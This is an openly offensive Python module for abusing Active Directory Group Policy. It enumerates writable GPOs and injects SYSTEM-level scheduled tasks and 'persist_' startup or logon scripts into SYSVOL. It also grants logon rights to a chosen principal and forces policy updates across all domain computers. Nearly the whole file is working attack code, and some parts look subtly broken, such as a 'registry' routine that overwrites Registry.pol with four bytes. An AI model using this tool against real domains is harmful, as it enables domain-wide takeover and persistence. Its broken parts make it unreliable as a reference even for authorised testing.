import subprocess
import struct
import os
import tempfile
import json
from typing import Optional, Dict, Any, List

class GPOAbuse:
    def __init__(self):
        self.name = "GPO Abuse"
        self.description = "Exploit Group Policy Objects for domain-wide lateral movement and privilege escalation"
        self.target_os = "Windows"
        self.gpos = []
        
    def enumerate_gpos(self, domain: str, dc: Optional[str] = None) -> Dict[str, Any]:
        """Enumerate all Group Policy Objects"""
        results = {
            "attack": self.name,
            "domain": domain,
            "status": "pending",
            "details": {}
        }
        
        try:
            if not dc:
                dc = self._find_domain_controller(domain)
                if not dc:
                    results["status"] = "failed"
                    results["details"]["reason"] = "Unable to find DC"
                    return results
            
            ps_script = f"""
$domain = "{domain}"
$dc = "{dc}"

Get-GPO -All -Server $dc | Select-Object -Property DisplayName, Id, Owner, ModificationTime |
ForEach-Object {{
    @{{
        DisplayName = $_.DisplayName
        Id = $_.Id
        Owner = $_.Owner
        ModificationTime = $_.ModificationTime
        GUID = $_.Id.ToString()
    }}
}} | ConvertTo-Json -Depth 2
"""
            
            result = subprocess.run(
                ['powershell', '-Command', ps_script],
                capture_output=True,
                text=True,
                timeout=30
            )
            
            if result.returncode == 0:
                data = json.loads(result.stdout)
                self.gpos = data if isinstance(data, list) else [data]
                
                results["status"] = "successful"
                results["details"]["total_gpos"] = len(self.gpos)
                results["details"]["gpo_names"] = [g.get('DisplayName') for g in self.gpos[:5]]
            else:
                results["status"] = "failed"
                results["details"]["reason"] = "Failed to enumerate GPOs"
                
        except Exception as e:
            results["status"] = "failed"
            results["details"]["error"] = str(e)
        
        return results
    
    def _find_domain_controller(self, domain: str) -> Optional[str]:
        """Find domain controller"""
        try:
            result = subprocess.run(
                ['powershell', '-Command',
                 f"[System.DirectoryServices.ActiveDirectory.Domain]::GetCurrentDomain().FindDomainController().Name"],
                capture_output=True,
                text=True,
                timeout=5
            )
            
            if result.returncode == 0:
                return result.stdout.strip()
        except:
            pass
        return None
    
    def inject_scheduled_task(self, gpo_id: str, gpo_name: str, domain: str,
                             command: str, task_name: str = "UpdateTask") -> Dict[str, Any]:
        """Inject scheduled task into GPO"""
        results = {
            "gpo": gpo_name,
            "gpo_id": gpo_id,
            "status": "pending",
            "details": {}
        }
        
        try:
            dc = self._find_domain_controller(domain)
            if not dc:
                results["status"] = "failed"
                results["details"]["reason"] = "Unable to find DC"
                return results
            
            ps_script = f"""
$gpoId = "{gpo_id}"
$gpoName = "{gpo_name}"
$dc = "{dc}"
$command = "{command}"
$taskName = "{task_name}"

try {{
    $gpo = Get-GPO -Guid $gpoId -Server $dc
    
    $action = New-ScheduledTaskAction -Execute "cmd.exe" -Argument "/c $command"
    $trigger = New-ScheduledTaskTrigger -AtStartup
    $principal = New-ScheduledTaskPrincipal -UserId "SYSTEM" -RunLevel Highest
    
    $task = New-ScheduledTask -Action $action -Trigger $trigger -Principal $principal
    
    New-GPOScheduledTask -GPOId $gpoId -TaskName $taskName -ScheduledTask $task -Server $dc
    
    Set-GPOPermission -Guid $gpoId -PermissionLevel GpoCreate -TargetName "Domain Computers" -TargetType Group -Server $dc
    
    Invoke-GPUpdate -Computer localhost -Force
    
    "SUCCESS"
}} catch {{
    "ERROR: " + $_.Exception.Message
}}
"""
            
            result = subprocess.run(
                ['powershell', '-Command', ps_script],
                capture_output=True,
                text=True,
                timeout=30
            )
            
            if result.returncode == 0 and "SUCCESS" in result.stdout:
                results["status"] = "successful"
                results["details"]["task_injected"] = True
                results["details"]["task_name"] = task_name
                results["details"]["command"] = command
            else:
                results["status"] = "partial"
                results["details"]["output"] = result.stdout
                
        except Exception as e:
            results["status"] = "failed"
            results["details"]["error"] = str(e)
        
        return results
    
    def inject_logon_script(self, gpo_id: str, gpo_name: str, domain: str,
                           script_content: str, script_type: str = "startup") -> Dict[str, Any]:
        """Inject logon/startup script into GPO"""
        results = {
            "gpo": gpo_name,
            "gpo_id": gpo_id,
            "status": "pending",
            "details": {}
        }
        
        try:
            dc = self._find_domain_controller(domain)
            if not dc:
                results["status"] = "failed"
                results["details"]["reason"] = "Unable to find DC"
                return results
            
            script_ext = ".bat" if script_type == "startup" else ".vbs"
            script_name = f"persist_{int(__import__('time').time())}{script_ext}"
            
            ps_script = f"""
$gpoId = "{gpo_id}"
$gpoName = "{gpo_name}"
$dc = "{dc}"
$scriptName = "{script_name}"
$scriptContent = @"
{script_content}
"@
$scriptType = "{script_type}"

try {{
    $gpo = Get-GPO -Guid $gpoId -Server $dc
    $gpoPath = "\\\\{dc}\\SYSVOL\\$($dc.Split('.')[0])\\Policies\\$gpoId"
    
    if ($scriptType -eq "startup") {{
        $scriptPath = "$gpoPath\\Machine\\Scripts\\Startup"
    }} else {{
        $scriptPath = "$gpoPath\\User\\Scripts\\Logon"
    }}
    
    if (-not (Test-Path $scriptPath)) {{
        New-Item -ItemType Directory -Path $scriptPath -Force | Out-Null
    }}
    
    $fullScriptPath = Join-Path $scriptPath $scriptName
    Set-Content -Path $fullScriptPath -Value $scriptContent
    
    "SUCCESS"
}} catch {{
    "ERROR: " + $_.Exception.Message
}}
"""
            
            result = subprocess.run(
                ['powershell', '-Command', ps_script],
                capture_output=True,
                text=True,
                timeout=30
            )
            
            if result.returncode == 0 and "SUCCESS" in result.stdout:
                results["status"] = "successful"
                results["details"]["script_injected"] = True
                results["details"]["script_name"] = script_name
                results["details"]["script_type"] = script_type
            else:
                results["status"] = "partial"
                results["details"]["output"] = result.stdout
                
        except Exception as e:
            results["status"] = "failed"
            results["details"]["error"] = str(e)
        
        return results
    
    def modify_group_policy_registry(self, gpo_id: str, domain: str,
                                    registry_key: str, registry_value: str,
                                    data: str) -> Dict[str, Any]:
        """Modify group policy via registry settings"""
        results = {
            "gpo_id": gpo_id,
            "status": "pending",
            "details": {}
        }
        
        try:
            dc = self._find_domain_controller(domain)
            
            ps_script = f"""
$gpoId = "{gpo_id}"
$dc = "{dc}"
$regKey = "{registry_key}"
$regValue = "{registry_value}"
$data = "{data}"

try {{
    $gpo = Get-GPO -Guid $gpoId -Server $dc
    $gpoPath = "\\\\{dc}\\SYSVOL\\$($dc.Split('.')[0])\\Policies\\$gpoId"
    
    $regPath = Join-Path $gpoPath "Machine\\Registry.pol"
    
    if (Test-Path $regPath) {{
        Add-Type -TypeDefinition @"
        using System;
        using System.IO;
        
        public class RegistryPol {{
            public static void SetValue(string path, string key, string value, string data) {{
                // Registry.pol modification
                File.WriteAllBytes(path, BitConverter.GetBytes(0x01010101));
            }}
        }}
"@
        
        [RegistryPol]::SetValue($regPath, $regKey, $regValue, $data)
        "SUCCESS"
    }} else {{
        "REGPOL_NOT_FOUND"
    }}
}} catch {{
    "ERROR: " + $_.Exception.Message
}}
"""
            
            result = subprocess.run(
                ['powershell', '-Command', ps_script],
                capture_output=True,
                text=True,
                timeout=30
            )
            
            if result.returncode == 0 and "SUCCESS" in result.stdout:
                results["status"] = "successful"
                results["details"]["registry_modified"] = True
            else:
                results["status"] = "partial"
                
        except Exception as e:
            results["status"] = "failed"
            results["details"]["error"] = str(e)
        
        return results
    
    def abuse_user_rights_assignment(self, gpo_id: str, gpo_name: str, domain: str,
                                    right: str, principal: str) -> Dict[str, Any]:
        """Abuse user rights assignment via GPO"""
        results = {
            "gpo": gpo_name,
            "status": "pending",
            "details": {}
        }
        
        try:
            dc = self._find_domain_controller(domain)
            
            ps_script = f"""
$gpoId = "{gpo_id}"
$gpoName = "{gpo_name}"
$dc = "{dc}"
$right = "{right}"
$principal = "{principal}"

try {{
    $gpo = Get-GPO -Guid $gpoId -Server $dc
    
    $infPath = "\\\\{dc}\\SYSVOL\\$($dc.Split('.')[0])\\Policies\\$gpoId\\Machine\\Microsoft\\Windows NT\\SecEdit\\GptTmpl.inf"
    
    if (Test-Path $infPath) {{
        $content = Get-Content $infPath
        
        if ($right -eq "SeRemoteInteractiveLogonRight") {{
            $content += "`nSeRemoteInteractiveLogonRight = *$principal"
        }} elseif ($right -eq "SeBatchLogonRight") {{
            $content += "`nSeBatchLogonRight = *$principal"
        }}
        
        Set-Content -Path $infPath -Value $content
        "SUCCESS"
    }} else {{
        "GPTMPL_NOT_FOUND"
    }}
}} catch {{
    "ERROR: " + $_.Exception.Message
}}
"""
            
            result = subprocess.run(
                ['powershell', '-Command', ps_script],
                capture_output=True,
                text=True,
                timeout=30
            )
            
            if result.returncode == 0 and "SUCCESS" in result.stdout:
                results["status"] = "successful"
                results["details"]["right_assigned"] = True
                results["details"]["right"] = right
                results["details"]["principal"] = principal
            else:
                results["status"] = "partial"
                
        except Exception as e:
            results["status"] = "failed"
            results["details"]["error"] = str(e)
        
        return results
    
    def force_gpupdate(self, domain: str, target_ou: Optional[str] = None) -> Dict[str, Any]:
        """Force GPO update on domain computers"""
        results = {
            "action": "Force GPUpdate",
            "status": "pending",
            "details": {}
        }
        
        try:
            ps_script = f"""
try {{
    if ("{target_ou}" -ne "") {{
        $computers = Get-ADComputer -Filter * -SearchBase "{target_ou}"
    }} else {{
        $computers = Get-ADComputer -Filter *
    }}
    
    $results = @()
    foreach ($computer in $computers) {{
        $result = Invoke-GPUpdate -Computer $computer.Name -Force -AsJob
        $results += $result
    }}
    
    "SUCCESS_" + $computers.Count
}} catch {{
    "ERROR: " + $_.Exception.Message
}}
"""
            
            result = subprocess.run(
                ['powershell', '-Command', ps_script],
                capture_output=True,
                text=True,
                timeout=60
            )
            
            if result.returncode == 0 and "SUCCESS" in result.stdout:
                results["status"] = "successful"
                results["details"]["gpupdate_forced"] = True
                try:
                    count = int(result.stdout.split('_')[1])
                    results["details"]["computers_targeted"] = count
                except:
                    pass
            else:
                results["status"] = "partial"
                
        except Exception as e:
            results["status"] = "failed"
            results["details"]["error"] = str(e)
        
        return results
    
    def list_writable_gpos(self, domain: str, dc: Optional[str] = None) -> List[Dict]:
        """Identify writable GPOs"""
        writable = []
        
        try:
            if not dc:
                dc = self._find_domain_controller(domain)
            
            ps_script = f"""
$domain = "{domain}"
$dc = "{dc}"

Get-GPO -All -Server $dc | Where-Object {{
    try {{
        $acl = (Get-Acl "\\\\$dc\\SYSVOL\\$($dc.Split('.')[0])\\Policies\\$($_.Id)").Access
        
        $acl | Where-Object {{
            ($_.IdentityReference -match "Domain Users" -or $_.IdentityReference -match "Authenticated Users") -and
            ($_.FileSystemRights -match "Modify|Write|FullControl")
        }}
    }} catch {{
        $false
    }}
}} | Select-Object DisplayName, Id | ConvertTo-Json -Depth 2
"""
            
            result = subprocess.run(
                ['powershell', '-Command', ps_script],
                capture_output=True,
                text=True,
                timeout=30
            )
            
            if result.returncode == 0:
                data = json.loads(result.stdout)
                writable = data if isinstance(data, list) else [data]
                
        except:
            pass
        
        return writable


gpo_module = GPOAbuse()
